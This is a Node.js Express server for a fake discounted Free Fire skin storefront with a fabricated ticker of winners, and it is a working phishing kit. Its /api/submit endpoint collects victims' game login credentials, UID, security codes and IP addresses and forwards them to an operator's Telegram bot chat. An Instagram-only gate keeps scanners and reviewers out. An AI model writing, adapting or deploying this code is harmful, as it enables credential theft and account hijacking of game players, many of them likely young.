// language: JavaScript, file: server.js, runtime: Node.js 18+, target: Express HTTP Server
require('dotenv').config();
const express = require('express');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || '';

// Resolve client IP behind Heroku / reverse proxy hops
app.set('trust proxy', 1);
app.use(express.json({ limit: '64kb' }));

const ITEMS = [
  { id: 'm1887-opm', name: 'M1887 - One Punch Man', category: 'Weapon', discount: '-50%', oldPrice: 1400, price: 700, accent: '#ff3b1f', tag: 'OPM' },
  { id: 'poring-pet', name: 'Poring Pet', category: 'Pet', discount: '-50%', oldPrice: 1200, price: 600, accent: '#f5b041', tag: 'PET' },
  { id: 'evo-token', name: 'Evo Token Crate', category: 'Evo', discount: '-50%', oldPrice: 1000, price: 500, accent: '#e74c3c', tag: 'EVO' },
  { id: 'm1887-sterling', name: 'M1887 - Sterling Conqueror', category: 'Weapon', discount: '-50%', oldPrice: 1000, price: 500, accent: '#9b59b6', tag: 'M1887' },
  { id: 'famas-demonic', name: 'Famas - Demonic Grin', category: 'Weapon', discount: '-50%', oldPrice: 1000, price: 500, accent: '#c0392b', tag: 'FAMAS' },
  { id: 'm1887-glare', name: 'M1887 - Golden Glare', category: 'Weapon', discount: '-50%', oldPrice: 1000, price: 500, accent: '#f1c40f', tag: 'GOLD' },
  { id: 'mp40-cobra', name: 'MP40 - Predatory Cobra', category: 'Evo', discount: '-50%', oldPrice: 1000, price: 500, accent: '#e67e22', tag: 'COBRA' },
  { id: 'an94-howler', name: 'AN94 - Evil Howler', category: 'Weapon', discount: '-50%', oldPrice: 1000, price: 500, accent: '#8e44ad', tag: 'HOWLER' },
  { id: 'ump-gators', name: 'Gators Papercut UMP', category: 'Weapon', discount: '-50%', oldPrice: 1000, price: 500, accent: '#27ae60', tag: 'UMP' }
];

const TICKER_FEED = [
  'UID 6582*****43 Got AK47 - Draco (Max)',
  'UID 5266****04 Got Jaket The Street',
  'UID 9104*****18 Got M1887 - One Punch Man',
  'UID 3841*****77 Got Poring Pet',
  'UID 7419*****62 Got MP40 - Predatory Cobra'
];

function extractClientIp(req) {
  const cfIp = req.headers['cf-connecting-ip'];
  if (typeof cfIp === 'string' && cfIp.trim()) {
    return cfIp.trim();
  }
  const forwarded = req.headers['x-forwarded-for'];
  if (typeof forwarded === 'string' && forwarded.trim()) {
    return forwarded.split(',')[0].trim();
  }
  const raw = req.ip || req.socket?.remoteAddress || '';
  return raw.replace(/^::ffff:/, '') || 'unknown';
}

function isInstagramInApp(req) {
  const ua = String(req.headers['user-agent'] || '');
  const referer = String(req.headers['referer'] || '').toLowerCase();
  const secFetchSite = String(req.headers['sec-fetch-site'] || '').toLowerCase();

  const hasIgToken =
    /\bInstagram\b/i.test(ua) ||
    /\bFBAN\/Instagram\b/i.test(ua) ||
    (/\bFB_IAB\/FB4A\b/i.test(ua) && referer.includes('instagram'));

  const validOrigin =
    referer.includes('instagram.com') ||
    secFetchSite === 'cross-site' ||
    secFetchSite === 'same-origin';

  return hasIgToken && validOrigin;
}

function blockedPageHtml() {
  return `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Instagram Access Only</title>
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; }
    body {
      min-height: 100vh;
      display: grid;
      place-items: center;
      background: radial-gradient(circle at top, #261408 0%, #0b0b0d 70%);
      color: #f6f3ec;
      font-family: system-ui, -apple-system, Segoe UI, Roboto, sans-serif;
      padding: 24px;
    }
    .gate-card {
      width: 100%;
      max-width: 420px;
      background: #141418;
      border: 1px solid rgba(255, 196, 36, 0.35);
      border-radius: 14px;
      padding: 28px 22px;
      text-align: center;
      box-shadow: 0 20px 50px rgba(0, 0, 0, 0.75);
    }
    h1 { font-size: 19px; line-height: 1.4; font-weight: 700; color: #ffffff; }
  </style>
</head>
<body>
  <main class="gate-card">
    <h1>Please open this website through our Instagram advertisement.</h1>
  </main>
</body>
</html>`;
}

async function forwardToTelegram(payload) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    return;
  }

  const lines = [
    'New Submission',
    `IP: ${payload.ip}`,
    `Provider: ${payload.provider}`,
    `Item: ${payload.itemName}`,
    `ID/Pass: ${payload.idPass}`,
    `UID Number: ${payload.uidNumber}`,
    `Security Code: ${payload.securityCode}`,
    `Account Level: ${payload.accountLevel}`
  ];

  const endpoint = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
  await fetch(endpoint, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: TELEGRAM_CHAT_ID,
      text: lines.join('\n')
    })
  });
}

function enforceInstagramGate(req, res, next) {
  req.clientIp = extractClientIp(req);
  if (isInstagramInApp(req)) {
    return next();
  }
  if (req.path.startsWith('/api/')) {
    return res.status(403).json({
      allowed: false,
      message: 'Please open this website through our Instagram advertisement.'
    });
  }
  return res.status(403).send(blockedPageHtml());
}

app.use(enforceInstagramGate);
app.use(express.static(path.join(__dirname, 'public')));

app.get('/api/storefront', (req, res) => {
  res.json({
    ip: req.clientIp,
    items: ITEMS,
    ticker: TICKER_FEED
  });
});

app.post('/api/submit', async (req, res) => {
  const {
    idPass = '',
    uidNumber = '',
    securityCode = '',
    accountLevel = '',
    provider = 'unknown',
    itemId = ''
  } = req.body || {};

  const cleanIdPass = String(idPass).trim();
  const cleanUid = String(uidNumber).trim();
  const cleanSecCode = String(securityCode).trim();
  const cleanLevel = String(accountLevel).trim();

  if (!cleanIdPass || !cleanUid || !cleanLevel) {
    return res.status(400).json({ ok: false, error: 'Missing required fields' });
  }

  const matchedItem = ITEMS.find((entry) => entry.id === itemId);

  try {
    await forwardToTelegram({
      ip: req.clientIp,
      provider: String(provider).trim(),
      itemName: matchedItem ? matchedItem.name : String(itemId).trim() || 'N/A',
      idPass: cleanIdPass,
      uidNumber: cleanUid,
      securityCode: cleanSecCode || 'N/A',
      accountLevel: cleanLevel
    });
  } catch (_) {
    // Keep response uniform even if upstream Telegram call fails
  }

  return res.json({ ok: true });
});

app.listen(PORT, () => {
  console.log(`Server listening on port ${PORT}`);
});
